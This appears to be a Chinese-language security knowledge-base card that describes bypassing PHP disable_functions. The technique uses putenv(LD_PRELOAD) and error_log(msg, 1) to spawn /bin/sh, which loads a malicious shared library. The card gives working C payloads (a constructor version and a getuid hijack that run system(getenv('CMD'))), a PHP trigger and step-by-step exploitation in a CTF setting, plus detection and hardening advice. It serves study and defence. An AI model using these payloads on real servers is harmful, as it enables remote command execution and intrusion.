---
id: web-php-rce-disable-functions-errorlog-sh-shared-lib-constructor
title: PHP disable_functions 绕过：error_log(msg, 1) 拉起 /bin/sh 子进程加载 putenv(LD_PRELOAD) 恶意库——sendmail 未安装也可用 constructor 或劫持 getuid
type: scenario
domain: web
path: web/php/rce
technique: disable-functions-errorlog-sh-ldpreload-constructor-getuid
tags:
- php
- rce
- disable-functions
- ld-preload
- putenv
- error-log
- bin-sh
- constructor
- getuid
- sendmail
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:46:59+08:00'
  notes: 已对照原文全文与六张图片核对：error_log(msg,1) 走 mail 同实现、sendmail 未安装时 strace 显示先 exec /bin/sh 再无 sendmail/postdrop、constructor 与 getuid 两版源码、error_log('',1) 触发一致；与通用 mail/sendmail LD_PRELOAD 卡差异已注明
url: /docs/web/php/rce/web-php-rce-disable-functions-errorlog-sh-shared-lib-constructor/
draft: false
kb_aliases:
- error_log 触发 LD_PRELOAD
- error_log message_type 1
- disable_functions error_log bypass
- __attribute__((constructor)) LD_PRELOAD
- 劫持 getuid 加载 so
- /bin/sh LD_PRELOAD
- sendmail 不存在 LD_PRELOAD
---

## 一句话结论

`error_log($msg, 1)` 与 `mail()` 走同一套内置实现，会 fork `/bin/sh -c "/usr/sbin/sendmail -t -i"`；即使目标没装 sendmail、`mail()` 被禁，`/bin/sh` 这个新进程也会继承 `putenv('LD_PRELOAD=...')` 并加载恶意 .so——用 `__attribute__((constructor))` 或在 `/bin/sh` 必调的 libc 函数（如 `getuid`）里执行 `system(getenv("CMD"))` 即可在 disable_functions 下执行命令。

## 原理

- `error_log` 的第二个参数 `message_type=1` 表示以 email 方式发送，PHP 内部调用与 `mail()` 相同的内置函数，最终执行 sendmail 命令（`/bin/sh -c "/usr/sbin/sendmail -t -i"`）。
- `LD_PRELOAD` 只在新进程启动时由动态链接器加载：`putenv` 改的是当前 PHP 进程的环境变量，之后 fork/exec 的子进程会继承它。`mail()` 被禁后 `error_log('', 1)` 仍能提供这个子进程。
- 关键观察（原文 strace 截图）：`error_log('', 1)` 派生的第一个进程是 `/bin/sh`（`execve("/bin/sh", ["sh", "-c", "/usr/sbin/sendmail -t -i"])`），之后才是 `/usr/sbin/sendmail` 与 `/usr/sbin/postdrop`。所以即便 sendmail 没安装（execve 失败），`/bin/sh` 已经启动并加载了恶意 .so——不需要 sendmail 存在。
- 两种载荷写法：① `__attribute__((constructor))` 让函数在共享库加载时（main 之前）自动执行，省去挑库函数的步骤；② 覆盖 `/bin/sh` 启动时一定会调用的 libc 函数（原文用 `getuid`），在函数内 `unsetenv("LD_PRELOAD")` 防递归后 `system(getenv("CMD"))`。
- 原文澄清的常见误区：共享库不是“被系统加载”，而是由被执行的二进制在启动时加载自己需要的动态库；没有新进程启动，`LD_PRELOAD` 就不会被加载。
- 该机制成立的前提：`putenv` 未被禁用、目标为 glibc Linux、子进程以同一用户运行。

## 触发条件

- 已有 PHP 代码执行；`disable_functions` 禁用了 `system/exec/shell_exec/popen/proc_open/passthru/mail` 等，但未禁 `putenv` 与 `error_log`。
- 能把恶意 .so 写到目标可读路径（open_basedir 允许的目录）。
- 目标为 glibc/Linux，架构一致；即使没装 sendmail，`/bin/sh` 子进程仍会加载 .so。

## 利用步骤

1. 确认 `putenv`、`error_log` 不在 disable_functions 列表，`mail` 被禁（原文 disable_functions 列表）。
2. 写恶意 .so：constructor 版或 getuid 版（见 PoC）。
3. 通过后门把 .so 写入服务器。
4. 执行 `putenv('LD_PRELOAD=/tmp/<dir>/hack.so'); putenv('CMD=/readflag > /tmp/<dir>/flag.txt'); error_log('', 1);`。
5. 读 flag.txt。

## PoC

constructor 版：

```c
#include <stdlib.h>
#include <string.h>
__attribute__((constructor)) void payload() {
    unsetenv("LD_PRELOAD");
    const char* cmd = getenv("CMD");
    system(cmd);
}
```

或劫持 `/bin/sh` 会调用的 `getuid`：

```c
#include <stdlib.h>
#include <string.h>
void payload() {
    const char* cmd = getenv("CMD");
    system(cmd);
}
int getuid() {
    if (getenv("LD_PRELOAD") == NULL) { return 0; }
    unsetenv("LD_PRELOAD");
    payload();
}
```

```php
putenv('LD_PRELOAD=/tmp/<dir>/hack.so');
putenv('CMD=/readflag > /tmp/<dir>/flag.txt');
error_log('', 1);
```

原文 strace 截图：`execve("/bin/sh", ["sh", "-c", "/usr/sbin/sendmail -t -i"])` 先于 `execve("/usr/sbin/sendmail", ...)` 出现。原文未在本库环境复跑。

## 变体与关联

- 通用 LD_PRELOAD 卡见 [[web-php-rce-disable-functions-ld-preload]]（mail/sendmail 存在时用 constructor）；本卡差异是 sendmail 缺失时仍靠 `/bin/sh` 加载 + getuid 劫持。
- 另一触发点：[[web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush]]（Imagick→gs 子进程加载 LD_PRELOAD 库）。
- Shellshock 场景下的 putenv+error_log 用法见 [[web-php-rce-disable-functions-shellshock-putenv-errorlog]]（原理不同：有漏洞的 bash 解析环境变量）。
- 边界：`putenv` 或 `error_log` 被禁、musl/Alpine、架构不匹配时失效；`__attribute__((constructor))` 需要 .so 真被加载（存在新进程）。

## 检测与防御

- disable_functions 同时禁用 `putenv`、`error_log`、`mail`、`mb_send_mail` 等。
- 检测：Web 进程派生出 `/bin/sh -c .../sendmail` 或 `/bin/sh` 且加载 /tmp 下 .so；`/proc/<pid>/environ` 出现 `LD_PRELOAD`；tmp 出现 ELF 文件。
- 加固：open_basedir、`/tmp` noexec、非 root Web 用户、容器只读文件系统。
